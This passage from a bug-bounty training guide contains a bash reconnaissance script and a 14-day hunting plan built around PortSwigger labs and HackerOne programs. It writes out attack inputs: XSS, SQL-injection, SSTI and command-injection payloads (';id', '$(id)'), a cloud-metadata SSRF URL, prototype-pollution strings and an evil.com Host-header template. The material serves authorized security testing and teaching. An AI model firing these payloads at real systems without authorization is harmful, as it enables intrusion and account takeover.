echo "[*] Starting recon on $TARGET"

# ═══════════════════════════════════════════
# PHASE 1: SUBDOMAIN ENUMERATION
# ═══════════════════════════════════════════

echo "[1/8] Subdomain enumeration..."

# Passive enumeration (no direct target contact)
subfinder -d $TARGET -all -silent -o subdomains/subfinder.txt
amass enum -passive -d $TARGET -o subdomains/amass.txt
assetfinder --subs-only $TARGET > subdomains/assetfinder.txt

# Certificate Transparency
curl -s "https://crt.sh/?q=%25.$TARGET&output=json" | \
  jq -r '.[].name_value' | sort -u > subdomains/crt.txt

# Combine and deduplicate
cat subdomains/*.txt | sort -u > subdomains/all_passive.txt
echo "[+] Found $(wc -l < subdomains/all_passive.txt) passive subdomains"

# Active DNS brute-force (uses wordlist)
puredns bruteforce ~/bounty/wordlists/best-dns-wordlist.txt $TARGET \
  -r ~/bounty/wordlists/resolvers.txt \
  -w subdomains/bruteforce.txt 2>/dev/null

# Combine everything
cat subdomains/all_passive.txt subdomains/bruteforce.txt | \
  sort -u > subdomains/all.txt

# DNS resolution (verify subdomains are alive)
puredns resolve subdomains/all.txt \
  -r ~/bounty/wordlists/resolvers.txt \
  -w subdomains/resolved.txt 2>/dev/null

echo "[+] $(wc -l < subdomains/resolved.txt) resolved subdomains"

# ═══════════════════════════════════════════
# PHASE 2: HTTP PROBING
# ═══════════════════════════════════════════

echo "[2/8] HTTP probing..."
httpx -l subdomains/resolved.txt -silent -title -tech-detect \
  -status-code -content-length -follow-redirects \
  -o subdomains/httpx_results.txt

# Extract just the live URLs
cat subdomains/httpx_results.txt | awk '{print $1}' > subdomains/live_urls.txt
echo "[+] $(wc -l < subdomains/live_urls.txt) live web servers"

# ═══════════════════════════════════════════
# PHASE 3: URL & ENDPOINT DISCOVERY
# ═══════════════════════════════════════════

echo "[3/8] URL discovery..."

# Wayback Machine & other archives
cat subdomains/resolved.txt | waybackurls > urls/wayback.txt
cat subdomains/resolved.txt | gau --threads 5 > urls/gau.txt

# Merge & filter interesting URLs
cat urls/wayback.txt urls/gau.txt | sort -u | \
  grep -E "\.(php|asp|aspx|jsp|json|js|action|do|cfm|cgi|pl|py|rb)" | \
  sort -u > urls/interesting_extensions.txt

# Extract potential parameters
cat urls/wayback.txt urls/gau.txt | sort -u | \
  grep "=" | sort -u > urls/parameterized.txt

echo "[+] $(wc -l < urls/parameterized.txt) URLs with parameters"

# ═══════════════════════════════════════════
# PHASE 4: JAVASCRIPT ANALYSIS
# ═══════════════════════════════════════════

echo "[4/8] JavaScript analysis..."

# Extract JS files
cat subdomains/live_urls.txt | getJS --complete --output js/all_js.txt

# Extract endpoints and secrets from JS
while read jsurl; do
  python3 -c "
import urllib.request, re
try:
    data = urllib.request.urlopen('$jsurl', timeout=10).read().decode('utf-8', errors='ignore')
    # Find API endpoints
    for m in re.findall(r'[\"'\''](\/api\/[^\"'\'']+)[\"'\'']', data):
        print('ENDPOINT: ' + m)
    # Find potential secrets
    for m in re.findall(r'[\"'\'']((?:sk|pk|api|key|secret|token|password|auth)[_-]?[A-Za-z0-9]{16,})[\"'\'']', data, re.I):
        print('SECRET: ' + m)
except: pass
" 2>/dev/null
done < js/all_js.txt > js/js_findings.txt 2>/dev/null

# ═══════════════════════════════════════════
# PHASE 5: TECHNOLOGY FINGERPRINTING  
# ═══════════════════════════════════════════

echo "[5/8] Technology detection..."
# httpx already detected tech, but let's also check specific indicators
cat subdomains/httpx_results.txt | grep -i "wordpress\|drupal\|joomla\|laravel\|django\|rails\|spring\|express\|angular\|react\|vue" > tech_notes.txt

# ═══════════════════════════════════════════
# PHASE 6: SCREENSHOT ALL LIVE HOSTS
# ═══════════════════════════════════════════

echo "[6/8] Screenshots..."
gowitness scan file -f subdomains/live_urls.txt --screenshot-path screenshots/

# ═══════════════════════════════════════════
# PHASE 7: NUCLEI VULNERABILITY SCANNING
# ═══════════════════════════════════════════

echo "[7/8] Nuclei scanning..."
nuclei -l subdomains/live_urls.txt \
  -severity critical,high,medium \
  -o nuclei/results.txt \
  -silent

echo "[+] Nuclei findings: $(wc -l < nuclei/results.txt)"

# ═══════════════════════════════════════════
# PHASE 8: QUICK WIN CHECKS
# ═══════════════════════════════════════════

echo "[8/8] Quick win checks..."

# Subdomain takeover check
nuclei -l subdomains/resolved.txt -t ~/nuclei-templates/http/takeovers/ \
  -o nuclei/takeovers.txt -silent

# CORS misconfiguration
# (Will check manually in Burp for complex cases)

# Open redirect in parameterized URLs
cat urls/parameterized.txt | grep -iE "redirect|return|next|url|link|goto|dest|redir|target|continue|window|to|out|view|login|logout|image|img|load|site|open|callback|return_to|checkout_url|continue|return_path|success|data|domain|dir|page|feed|host|port|path" > urls/potential_open_redirects.txt

echo ""
echo "════════════════════════════════════════"
echo "RECON COMPLETE. Key files:"
echo "  Subdomains: subdomains/live_urls.txt"
echo "  Parameters: urls/parameterized.txt"
echo "  JS Finds:   js/js_findings.txt"
echo "  Nuclei:     nuclei/results.txt"
echo "  Takeovers:  nuclei/takeovers.txt"
echo "════════════════════════════════════════"
```

## 3.3 Manual Hunting Methodology — The "Logic-First" Approach

```
After recon, THIS is where bugs are found.

THE 7-STEP MANUAL HUNTING PROCESS:

STEP 1: MAP THE APPLICATION (2-3 hours)
├─ Browse every page as unauthenticated user
├─ Register an account, note the flow
├─ Browse every page as authenticated user  
├─ Identify all user roles (user, admin, moderator, etc.)
├─ Document all features (search, upload, settings, payments, etc.)
├─ Note every form, every input field, every file upload
├─ Check robots.txt, sitemap.xml, security.txt
├─ Review page source for comments, hidden fields, JS files
└─ BUILD A MENTAL MODEL of how the application works

STEP 2: IDENTIFY THE AUTHENTICATION SYSTEM (1-2 hours)
├─ How does login work? (session cookie, JWT, API key?)
├─ Is there OAuth/SSO? With which providers?
├─ How does password reset work?
├─ Is there 2FA? How is it implemented?
├─ How are sessions invalidated?
├─ Are there API keys/tokens for programmatic access?
└─ Document ALL authentication-related endpoints

STEP 3: AUTHORIZATION TESTING (2-4 hours) ★ HIGHEST ROI ★
├─ Set up Autorize in Burp Suite
│   ├─ Session 1 (Proxy): Admin/privileged user
│   ├─ Session 2 (Autorize): Regular/unprivileged user
│   └─ Let Autorize replay every request with low-priv session
├─ For every API endpoint:
│   ├─ Can an unauthenticated user access it?
│   ├─ Can User B access User A's data?
│   ├─ Can a regular user access admin endpoints?
│   └─ Can a deleted/suspended user still access resources?
├─ Test IDOR on every identifier in every request
│   ├─ User IDs, document IDs, order IDs, message IDs
│   ├─ UUIDs (try leaking them elsewhere first)
│   └─ File paths, S3 bucket keys
└─ Test horizontal AND vertical privilege escalation

STEP 4: INPUT VALIDATION TESTING (2-3 hours)
├─ Every input field: Test for XSS, SQLi, SSTI, Command Injection
├─ File uploads: What file types are accepted? Can you upload .html? .svg? .php?
├─ Headers: Test Host, X-Forwarded-For, Referer for injection
├─ API parameters: Remove required fields, add extra fields, change types
├─ Content-Type manipulation: JSON → XML (XXE potential)
└─ Unicode/encoding tricks: %00 null bytes, unicode normalization

STEP 5: BUSINESS LOGIC TESTING (2-4 hours) ★ SECOND HIGHEST ROI ★
├─ E-commerce: Price manipulation, coupon abuse, negative quantities
├─ Authentication: Password reset flow, account creation flow
├─ Payments: Can you skip payment? Pay less? Get refund + keep item?
├─ Rate limiting: Brute-force, resource exhaustion, spam
├─ Multi-step flows: Can you skip steps? Repeat steps? Go backwards?
├─ Race conditions: Simultaneous requests on critical operations
└─ Feature interactions: Do two features together cause unintended behavior?

STEP 6: INFRASTRUCTURE TESTING (1-2 hours)
├─ Subdomain takeover (from recon phase)
├─ CORS misconfiguration (test with Origin: https://evil.com)
├─ SSRF on any URL input
├─ Open redirect on any redirect parameter
├─ Information disclosure (error pages, stack traces, debug endpoints)
├─ Security headers check (CSP, HSTS, X-Frame-Options)
└─ API documentation (Swagger/OpenAPI) — often exposes hidden endpoints

STEP 7: CHAIN AND ESCALATE (1-2 hours)
├─ Can you chain a low-severity bug into a high-severity impact?
│   ├─ Open Redirect + OAuth → Account Takeover
│   ├─ Self-XSS + CSRF → Stored XSS affecting other users
│   ├─ IDOR (read) + CSRF → Unauthorized actions
│   ├─ Information Disclosure + Password Reset → ATO
│   └─ SSRF + Cloud Metadata → Full Infrastructure Access
└─ ALWAYS think: "What's the worst thing an attacker can do with this?"
```

---

# SECTION 4: THE 14-DAY COMBAT PLAN

```
DAILY STRUCTURE:
06:00 - 07:00  Theory study (1 hour)
07:00 - 08:00  Lab practice (1 hour)
08:00 - 08:30  Break + food
08:30 - 13:00  Active hunting / target work (4.5 hours)
13:00 - 14:00  Break + food
14:00 - 18:00  Active hunting continued (4 hours)
18:00 - 19:00  Break + exercise (MANDATORY — cognitive performance)
19:00 - 21:00  Report writing / study (2 hours)
21:00 - 22:00  Community engagement + review (1 hour)
22:00 - 06:00  Sleep (MANDATORY — memory consolidation)

TOTAL: ~13 hours/day active work
```

---

## DAY 1: FOUNDATION & ENVIRONMENT

### Morning Theory (06:00-07:00):
```
STUDY:
□ HTTP protocol deep dive (read Section 2.1 above twice)
□ Read: https://developer.mozilla.org/en-US/docs/Web/HTTP/Overview
□ Understand request/response cycle completely
□ Learn every HTTP status code meaning
□ Understand cookies, sessions, and state management
```

### Lab (07:00-08:00):
```
SETUP:
□ Install Kali Linux (or configure WSL2)
□ Run post-install script from Section 1.2
□ Install Burp Suite Community
□ Configure browser proxy → Burp Suite (127.0.0.1:8080)
□ Install Burp CA certificate in browser
□ Install all browser extensions listed in Section 1.3
□ Browse ANY website through Burp — observe HTTP traffic
□ Practice: intercept a login request, read every header, understand every field

HANDS-ON EXERCISE:
1. Go to https://httpbin.org through Burp
2. Send requests to /get, /post, /headers, /cookies
3. Modify requests in Burp Repeater
4. Understand how the proxy intercepts and modifies traffic
```

### Active Work (08:30-18:00):
```
PLATFORM SETUP:
□ Create accounts on: HackerOne, Bugcrowd, Intigriti, Bugv
□ Complete HackerOne's Hacker101 CTF — first 6 challenges
   https://ctf.hacker101.com/
   These teach: XSS, SQLi, authentication bugs, authorization bugs
□ Read 10 disclosed reports on HackerOne (Hacktivity feed)
   → Filter by "Disclosed" + sort by "Upvotes"
   → Study: what was the bug, how was it found, how was it reported

TARGET: Complete at least 4 CTF challenges and read 10 real reports today.
```

### Evening (19:00-22:00):
```
□ Write notes on every CTF challenge you solved
□ Read: OWASP Top 10 (latest) — https://owasp.org/www-project-top-ten/
□ Join Discord servers: 
  - Bug Bounty Forum
  - HackerOne Community
  - Nahamsec's server
  - Bug Bounty Nepal
□ Follow on Twitter/X: @NahamSec, @staborgs, @jhaddix, @toaborgs, 
  @samaborgs, @InsiderPhD, @Bugcrowd
□ Watch: NahamSec "How to Get Started in Bug Bounties" (YouTube)
```

---

## DAY 2: RECON MASTERY & FIRST TARGET

### Morning Theory (06:00-07:00):
```
STUDY:
□ DNS deep dive (read Section 2.1 DNS section)
□ Subdomain enumeration theory
□ Read: "The Bug Hunter's Methodology" by Jason Haddix
  → https://www.youtube.com/watch?v=HmDY7w8AbR4 (latest version)
  → This is THE most important methodology talk. Watch it completely.
```

### Lab (07:00-08:00):
```
TOOL INSTALLATION:
□ Install ALL Tier 2 tools from Section 1.3
□ Run each tool against a test domain to verify it works:
   subfinder -d example.com
   httpx -u https://example.com
   nuclei -u https://example.com -silent
□ Install resolvers list:
   wget https://raw.githubusercontent.com/trickest/resolvers/main/resolvers-trusted.txt \
     -O ~/bounty/wordlists/resolvers.txt
```

### Active Work (08:30-18:00):
```
FIRST REAL TARGET:
□ Choose a HackerOne program with wide scope (*.target.com)
  RECOMMENDATION: Pick a large company with many acquisitions
□ Run the FULL recon script from Section 3.2 against your target
□ While recon runs, manually browse the main application
□ Create TWO accounts on the target (User A and User B)
□ Document every feature you discover
□ Start the application map (Step 1 from Section 3.3)

PARALLEL: Continue Hacker101 CTF — complete remaining challenges

OUTPUT REQUIRED:
- Completed recon results directory
- Application map document (features, endpoints, roles)
- List of "interesting" findings from recon (unusual subdomains, exposed services)
```

### Evening (19:00-22:00):
```
□ Review recon results — prioritize targets:
  1. Admin panels on subdomains
  2. API documentation (Swagger/OpenAPI)
  3. Staging/dev environments
  4. Forgotten/old subdomains
  5. Services running on non-standard ports
□ Complete Hacker101 remaining challenges
□ Read 5 more disclosed reports focusing on RECON-based findings
□ Watch: "Bug Bounty Recon" by @jhaddix (YouTube)
```

---

## DAY 3: AUTHENTICATION ATTACKS

### Morning Theory (06:00-07:00):
```
STUDY:
□ Read Section 2.2 completely (Authentication & Session Management)
□ Focus on OAuth 2.0 flow — draw it out on paper
□ Study JWT structure — decode tokens at jwt.io
□ Read: https://portswigger.net/web-security/authentication
```

### Lab (07:00-08:00):
```
PORTSWIGGER WEB SECURITY ACADEMY:
□ Complete ALL "Authentication" labs:
   https://portswigger.net/web-security/authentication
   Labs include:
   - Username enumeration via different responses
   - Password brute-force via account lock
   - Broken brute-force protection
   - Username enumeration via response timing
   - 2FA simple bypass
   - 2FA broken logic
□ These labs are PERFECTLY designed to teach you exploitation
```

### Active Work (08:30-18:00):
```
ON YOUR REAL TARGET:
□ Map the COMPLETE authentication system:
  - Login flow (capture in Burp)
  - Registration flow
  - Password reset flow
  - OAuth/social login flow (if any)
  - Session management (cookie flags, JWT analysis)
  - 2FA implementation
  - Account lockout behavior
  - "Remember me" functionality

□ Test each attack from Section 2.2:
  - [ ] Password reset: Host header injection
  - [ ] Password reset: Token in response
  - [ ] Password reset: Token predictability
  - [ ] Password reset: Rate limiting on OTP
  - [ ] OAuth: redirect_uri manipulation
  - [ ] OAuth: state parameter validation
  - [ ] JWT: Algorithm confusion (if JWT is used)
  - [ ] Session: Fixation, persistence after logout
  - [ ] 2FA: Can you skip the 2FA step?
  - [ ] Login: User enumeration via error messages

CRITICAL EXERCISE:
Set up Burp's match and replace to add these headers to EVERY request:
- X-Forwarded-For: 127.0.0.1  
- X-Forwarded-Host: evil.com
Monitor which endpoints reflect or use these headers.
```

### Evening (19:00-22:00):
```
□ Complete PortSwigger Authentication labs (all remaining)
□ Read 5 disclosed reports on authentication bugs
□ Search HackerOne Hacktivity for:
  "account takeover" "password reset" "OAuth" "authentication bypass"
□ Read Samip Aryal's publicly disclosed reports (search on Google/Twitter)
□ Write summary of every authentication vulnerability class
```

---

## DAY 4: AUTHORIZATION & IDOR MASTERY

### Morning Theory (06:00-07:00):
```
STUDY:
□ Read Section 2.3 completely (Authorization & Access Control)
□ Read: https://portswigger.net/web-security/access-control
□ Understand the difference between horizontal and vertical escalation
□ Study IDOR bypass techniques — memorize all from Section 2.3
```

### Lab (07:00-08:00):
```
PORTSWIGGER LABS:
□ Complete ALL "Access Control" labs:
   - Unprotected admin functionality
   - Parameter-based access control
   - User role controlled by request parameter
   - User ID controlled by request parameter
   - Insecure direct object references
   - Multi-step process with broken access control
   - Method-based access control
```

### Active Work (08:30-18:00):
```
IDOR HUNTING DAY — Your highest ROI activity:

SETUP:
□ Install and configure Autorize in Burp Suite
□ Login as User A in main browser (through Burp proxy)
□ Login as User B in a different browser/incognito
□ Copy User B's session cookie into Autorize

SYSTEMATIC TESTING:
Browse the ENTIRE application as User A while Autorize replays as User B.

For EVERY request that contains an identifier:
□ Change the ID to another user's ID
□ Try accessing with no authentication (remove session cookie)
□ Try accessing from a lower-privilege account

Focus areas for IDOR:
□ /api/user/{id}/profile
□ /api/user/{id}/settings  
□ /api/user/{id}/messages
□ /api/user/{id}/documents
□ /api/orders/{id}
□ /api/invoices/{id}
□ File download endpoints: /download?file={id}
□ Export endpoints: /export?report_id={id}
□ Admin endpoints accessible to regular users

ALSO TEST:
□ Can User B modify User A's data? (write IDOR — higher severity)
□ Can User B delete User A's resources?
□ Mass assignment: Add extra fields to update requests
  {"name":"test"} → {"name":"test","role":"admin","verified":true}
```

### Evening (19:00-22:00):
```
□ Complete all PortSwigger Access Control labs
□ Read 10 IDOR reports from HackerOne Hacktivity
□ Watch: "IDOR Tutorial" by InsiderPhD (YouTube)
□ Document every IDOR pattern you've tested
□ Plan: Which endpoints haven't you tested yet?
```

---

## DAY 5: XSS & CLIENT-SIDE ATTACKS

### Morning Theory (06:00-07:00):
```
STUDY:
□ Read XSS section from 2.4 completely
□ Read: https://portswigger.net/web-security/cross-site-scripting
□ Study CSP (Content Security Policy) and bypass techniques
□ Understand DOM-based XSS sources and sinks
```

### Lab (07:00-08:00):
```
PORTSWIGGER LABS:
□ Complete 10+ XSS labs (they have 30+, do the most relevant):
   - Reflected XSS into HTML context
   - Stored XSS into HTML context
   - DOM XSS in document.write sink
   - DOM XSS in innerHTML sink
   - Reflected XSS with event handlers blocked
   - Reflected XSS in canonical link tag
   - Reflected XSS into a template literal
   - Stored XSS into onclick event handler
```

### Active Work (08:30-18:00):
```
XSS HUNTING ON YOUR TARGET:

SYSTEMATIC APPROACH:
1. Identify ALL input reflection points:
   □ Search functionality
   □ User profile fields (name, bio, website)
   □ Comment/review systems
   □ Contact forms
   □ Error messages
   □ URL parameters reflected in page
   □ HTTP headers reflected in page

2. For each reflection point:
   □ Submit: test<>"'/ and observe what gets filtered/encoded
   □ Check the CONTEXT of reflection:
     - Inside HTML tags? → Try <img src=x onerror=alert(1)>
     - Inside attribute? → Try " onmouseover="alert(1)
     - Inside JavaScript? → Try </script><script>alert(1)</script>
     - Inside a comment? → Try --><script>alert(1)</script><!--
   □ If basic payloads fail, use Level 3-6 bypasses from Section 2.4
   □ Test in Burp Repeater first, then verify in browser

3. DOM XSS hunting:
   □ Review JavaScript files for dangerous sinks
   □ Use browser DevTools → Sources → search for: 
     innerHTML, document.write, eval, location, $.html
   □ Trace data flow from URL/input to sink
   □ Use DOM Invader (Burp Suite built-in tool)

4. If you find XSS, ESCALATE THE IMPACT:
   □ Don't just alert(1)
   □ Prove: session theft, account takeover, or data exfiltration
   □ Write POC that does something impactful

ALSO TEST TODAY:
□ CSRF on state-changing actions (if SameSite cookie isn't Strict)
□ Clickjacking (if X-Frame-Options is missing)
□ Open Redirect (all redirect parameters found in recon)
```

### Evening (19:00-22:00):
```
□ Complete 5 more PortSwigger XSS labs
□ Practice at: https://xss-game.appspot.com/
□ Read: "XSS to Account Takeover" reports on HackerOne
□ Study CSP bypass techniques
□ Document all XSS findings (even if they seem low severity)
```

---

## DAY 6: SSRF, INJECTION & SERVER-SIDE ATTACKS

### Morning Theory (06:00-07:00):
```
STUDY:
□ Read SSRF section from 2.4 completely  
□ Read SQL injection section
□ Read: https://portswigger.net/web-security/ssrf
□ Read: https://portswigger.net/web-security/server-side-template-injection
□ Understand SSTI (Server-Side Template Injection)
□ Understand XXE (XML External Entity Injection)
```

### Lab (07:00-08:00):
```
PORTSWIGGER LABS:
□ Complete ALL SSRF labs (5+)
□ Complete 3 SQLi labs (blind techniques)
□ Complete 2 SSTI labs
□ Complete 2 XXE labs
```

### Active Work (08:30-18:00):
```
SERVER-SIDE HUNTING:

SSRF TESTING:
□ Set up interactsh-client (out-of-band callback server)
  $ interactsh-client
  → Note your unique callback domain

□ Test every URL input for SSRF:
  - Webhook URLs
  - Image URL inputs
  - Import from URL features
  - PDF/document generators
  - Preview/unfurl features (link previews)
  - OAuth callback URLs

□ For each: try your interactsh URL first (blind SSRF detection)
  Then try: http://169.254.169.254/latest/meta-data/ (cloud metadata)
  Apply bypasses from Section 2.4 if blocked

SQL INJECTION TESTING:
□ Every search field, filter, sort parameter
□ Login forms
□ API parameters (especially numeric IDs)
□ Test: ' OR 1=1-- , ' AND SLEEP(5)-- , 1 UNION SELECT null--
□ If you confirm injection, use sqlmap CAREFULLY

SSTI TESTING:
□ Test in: email templates, PDF generators, any "template" feature
□ Payloads: {{7*7}}, ${7*7}, <%= 7*7 %>, {{config}}, {{self}}
□ If 49 appears → SSTI confirmed → check which template engine

COMMAND INJECTION:
□ Test in: file operations, DNS lookups, ping features
□ Payloads: ;id, |id, `id`, $(id), || id, && id
□ Use time delays: ;sleep 10, |sleep 10
```

### Evening (19:00-22:00):
```
□ Complete remaining PortSwigger SSRF and injection labs
□ Read 5 SSRF reports on HackerOne
□ Study: AWS/GCP/Azure metadata endpoints
□ Review your target notes — what haven't you tested yet?
□ Plan Day 7 targets based on gaps in your testing
```

---

## DAY 7: BUSINESS LOGIC & ADVANCED TECHNIQUES

### Morning Theory (06:00-07:00):
```
STUDY:
□ Read Section 2.5 completely (Business Logic)
□ Read: https://portswigger.net/web-security/logic-flaws
□ Study race condition theory
□ Read: https://portswigger.net/web-security/race-conditions
   (PortSwigger's 2023 race condition research is groundbreaking)
```

### Lab (07:00-08:00):
```
PORTSWIGGER LABS:
□ Complete ALL business logic labs
□ Complete ALL race condition labs
□ These are HARDER than injection labs — they require THINKING
```

### Active Work (08:30-18:00):
```
BUSINESS LOGIC DEEP DIVE:

RACE CONDITION TESTING:
□ Identify critical operations in your target:
  - Payment processing
  - Coupon/discount application
  - Account balance operations
  - Vote/like/follow actions
  - Invitation/registration codes
  - File uploads that trigger processing
  
□ Use Turbo Intruder to send 20-50 simultaneous requests
□ Check: did the operation execute multiple times?

FLOW MANIPULATION:
□ Map multi-step processes (registration, checkout, settings change)
□ Try skipping steps (go directly to step 3 URL)
□ Try repeating steps
□ Try going backwards
□ Change data between steps

PAYMENT LOGIC (if applicable):
□ Negative quantity/amount
□ Zero-value transactions
□ Currency manipulation  
□ Coupon stacking
□ Price change between cart and checkout

2FA BYPASS ATTEMPTS:
□ After login + before 2FA, try accessing protected pages directly
□ Change the response from "requires_2fa: true" to false
□ Check if backup codes have brute-force protection
□ Remove the 2FA parameter from the request entirely
□ Use another user's 2FA code on your account
```

### Evening (19:00-22:00):
```
□ Review ALL findings from Days 1-7
□ Any potential bugs? Start drafting reports
□ Read: race condition and business logic reports on HackerOne
□ Plan Week 2: Choose 2 new targets based on what you've learned
□ MILESTONE CHECK: You should have found at least 1-2 potential bugs
  If not, switch to a different target with wider scope
```

---

## DAY 8: API HACKING & GRAPHQL

### Morning Theory (06:00-07:00):
```
STUDY:
□ REST API security: authentication, rate limiting, input validation
□ GraphQL security: introspection, injection, authorization
□ Read: https://portswigger.net/web-security/graphql
□ Study: API versioning, hidden endpoints, mass assignment
□ OWASP API Security Top 10
```

### Lab (07:00-08:00):
```
□ Complete PortSwigger GraphQL labs
□ Practice API testing with Postman/Insomnia
□ Set up mitmproxy for mobile API interception
```

### Active Work (08:30-18:00):
```
API HUNTING:

REST API TESTING:
□ Find API documentation:
  - /api/docs, /swagger.json, /openapi.json
  - /api/v1/, /api/v2/ (version enumeration)
  - /.well-known/ directory
  - JavaScript files (API endpoints embedded in code)
  
□ For every API endpoint discovered:
  - Test authentication (remove tokens, use expired tokens)
  - Test authorization (access other users' resources)
  - Test input validation (inject in all parameters)
  - Test rate limiting (rapid repeated requests)
  - Test mass assignment (add extra fields)
  - Test method enumeration (GET, POST, PUT, DELETE, PATCH)
  - Test content-type switching (JSON → XML for XXE)

GRAPHQL TESTING:
□ Detect GraphQL endpoints:
  - /graphql, /graphql/console, /graphiql, /v1/graphql
  
□ Introspection query (reveals entire API schema):
  {"query": "{__schema{types{name,fields{name,type{name}}}}}"}
  
□ If introspection is disabled, use clairvoyance tool for suggestion-based discovery

□ Test for:
  - Query depth attacks (nested queries → DoS)
  - Batch queries (bypass rate limiting)
  - Field-level authorization (can you query admin fields?)
  - Mutation authorization (can you perform admin mutations?)
  - SQL injection in GraphQL arguments
  - IDOR in GraphQL queries

MOBILE API TESTING (HIGH VALUE — less tested):
□ Set up mitmproxy or Burp as proxy on your phone
□ Install target's mobile app
□ Browse the app — observe ALL API calls
□ Mobile apps often use DIFFERENT (older, less secure) API endpoints
□ Look for:
  - Hardcoded API keys
  - Certificate pinning (bypass with Frida/Objection)
  - Hidden API parameters
  - Different authorization model than web
```

### Evening (19:00-22:00):
```
□ Document all API endpoints discovered
□ Read 5 API security reports from HackerOne
□ Study GraphQL-specific attack techniques
□ Plan: Which mobile apps can you test?
□ Write up any findings from today
```

---

## DAY 9: ADVANCED EXPLOITATION & CHAINING

### Morning Theory (06:00-07:00):
```
STUDY:
□ Vulnerability chaining methodology
□ Prototype pollution (client-side and server-side)
□ HTTP request smuggling (read PortSwigger research)
□ WebSocket security
□ Cache poisoning
□ Read: Top HackerOne reports of 2024 — study the chains
```

### Lab (07:00-08:00):
```
PORTSWIGGER LABS:
□ HTTP Request Smuggling labs (at least 3)
□ Web cache poisoning labs (at least 2)
□ WebSocket labs
□ Prototype pollution labs
```

### Active Work (08:30-18:00):
```
CHAINING & ESCALATION:

REVIEW ALL YOUR FINDINGS:
□ List every bug you've found, even low severity
□ For each bug, ask: "Can I chain this with something else?"

COMMON HIGH-VALUE CHAINS:
□ Self-XSS + CSRF = Stored XSS (if CSRF is possible)
□ Open Redirect + OAuth = Token Theft → ATO
□ IDOR (read) + Sensitive Data = Privacy violation
□ Information Disclosure + Password Reset = ATO
□ XSS + CSRF Token Theft = Arbitrary actions as victim
□ SSRF + Cloud Metadata = Infrastructure compromise
□ Subdomain Takeover + Cookie Scope = Session hijacking
□ Race Condition + Financial Operation = Money manipulation

ADVANCED TESTING:
□ HTTP Request Smuggling:
  Test CL.TE and TE.CL on your target's infrastructure
  Use HTTP Request Smuggler Burp extension

□ Cache Poisoning:
  Add unkeyed headers (X-Forwarded-Host, X-Original-URL)
  Check if the poisoned response gets cached and served to other users

□ WebSocket Testing:
  Intercept WebSocket traffic in Burp
  Test for: injection, authorization, origin validation

□ Prototype Pollution:
  Test in URL: ?__proto__[test]=polluted
  Test in JSON: {"__proto__":{"test":"polluted"}}
  Check: Does 'test' in {} return true?
```

### Evening (19:00-22:00):
```
□ WRITE REPORTS for all confirmed vulnerabilities
□ Follow the reporting template from Section 5
□ Peer review: Have someone in Bug Bounty Nepal review your report
□ Read: "How to write a great bug bounty report" by HackerOne
□ Submit your first report(s)!
```

---

## DAY 10: SECOND TARGET & REPORT SUBMISSION

### Morning Theory (06:00-07:00):
```
STUDY:
□ Read 10 HIGH-BOUNTY reports ($5000+) from HackerOne Hacktivity
□ Study what makes them high-severity
□ Analyze the communication style
□ Note: How do they prove impact?
```

### Lab (07:00-08:00):
```
□ Select your SECOND target
□ Choose based on: complex authentication, financial operations, 
  or social features (these have the most business logic surface area)
□ Start recon pipeline on new target
```

### Active Work (08:30-18:00):
```
DUAL-TRACK APPROACH:

Track 1 — First Target (morning):
□ Submit any pending reports
□ Return to untested areas
□ Try new attack vectors you learned on Days 8-9
□ Look at newly deployed features (changelog, blog posts)

Track 2 — Second Target (afternoon):
□ Complete recon
□ Start application mapping
□ Begin authentication testing
□ Begin authorization testing
□ Focus on areas where you're strongest (likely auth/authz by now)
```

### Evening (19:00-22:00):
```
□ Review triager feedback on submitted reports
□ Respond promptly and professionally to any questions
□ Continue mapping second target
□ Document methodology improvements based on experience
```

---

## DAY 11: SPECIALIZATION — BECOME THE EXPERT

### Morning Theory (06:00-07:00):
```
STUDY:
□ Pick YOUR specialty based on what you're best at:
  Option A: Authentication/OAuth bugs (like Samip Aryal)
  Option B: IDOR/Authorization bugs
  Option C: Business logic/race conditions
  Option D: API security
□ Deep-dive into your chosen specialty
□ Read EVERY public report in that category
```

### Active Work (07:00-18:00):
```
SPECIALIST HUNTING:

Apply your specialty systematically across MULTIPLE targets:
□ If Authentication specialist:
  → Test OAuth on 5 different programs today
  → Each implementation has unique quirks
  → Focus on redirect_uri validation differences

□ If IDOR specialist:
  → Test 3 different APIs today
  → Focus on write-IDORs (higher severity)
  → Look for UUID patterns and leakage points

□ If Business Logic specialist:
  → Focus on e-commerce and fintech targets
  → Test payment flows on 3 different applications
  → Race condition testing on every financial operation

□ If API specialist:
  → Find hidden API documentation on 5 targets
  → Test mobile app APIs (often less secure)
  → GraphQL introspection on multiple targets

TARGET: Find and report 2+ bugs today
```

### Evening (19:00-22:00):
```
□ Submit all reports
□ Refine your methodology based on what worked
□ Create your own checklist (customized from Section 3.3)
□ Study your specialty's cutting-edge research papers
```

---

## DAY 12: AUTOMATION & SCALING

### Morning Theory (06:00-07:00):
```
STUDY:
□ Learn to write custom Nuclei templates
□ Learn Turbo Intruder scripting
□ Understand continuous recon (monitoring for new assets)
```

### Active Work (07:00-18:00):
```
BUILD YOUR AUTOMATION:

1. Custom Nuclei Templates for YOUR Findings:
   Every bug pattern you find → create a Nuclei template
   → Now you can test it across ALL programs automatically

   Example custom template:
   ```yaml
   id: custom-host-header-injection
   info:
     name: Host Header Injection in Password Reset
     severity: high
   requests:
     - method: POST
       path:
         - "{{BaseURL}}/forgot-password"
       headers:
         Host: "evil.com"
       body: "email=test@test.com"
       matchers:
         - type: word
           words:
             - "evil.com"
   ```

2. Continuous Recon Pipeline:
   Set up a cron job to run recon weekly on your targets:
   → New subdomains = new attack surface = less competition

3. Custom Scripts:
   Write Python scripts for your specialty:
   - OAuth redirect_uri fuzzer
   - IDOR brute-forcer with smart ID generation
   - Rate limit bypass tester
   - JWT manipulation tool

4. Monitor Target Changes:
   - Subscribe to target's changelog/blog
   - Set up alerts for new subdomains (subfinder -d target.com -monitor)
   - Check for new JavaScript files (indicates new features)

CONTINUE HUNTING on both targets while automation runs
```

### Evening (19:00-22:00):
```
□ Test your automation against known-vulnerable targets
□ Refine templates based on results
□ Read about advanced automation techniques
□ Plan Day 13-14 targets
```

---

## DAY 13: FULL-SPECTRUM ASSAULT

### Active Work (06:00-22:00):
```
TODAY IS ALL HUNTING. Minimum theory — maximum exploitation.

STRATEGY: Wide scope, specialist focus
□ Choose 3-5 targets with wide scope
□ Run automated recon on all simultaneously
□ While recon runs, manually test authentication/authorization
□ Apply your specialty to each target
□ Look for low-hanging fruit (Nuclei findings, subdomain takeovers)
□ Test all JavaScript files for hardcoded secrets
□ Check for exposed .git, .env, .DS_Store files
□ Test every form and API endpoint

HUNT-SPECIFIC TRICKS:
□ Search GitHub for target's code/credentials:
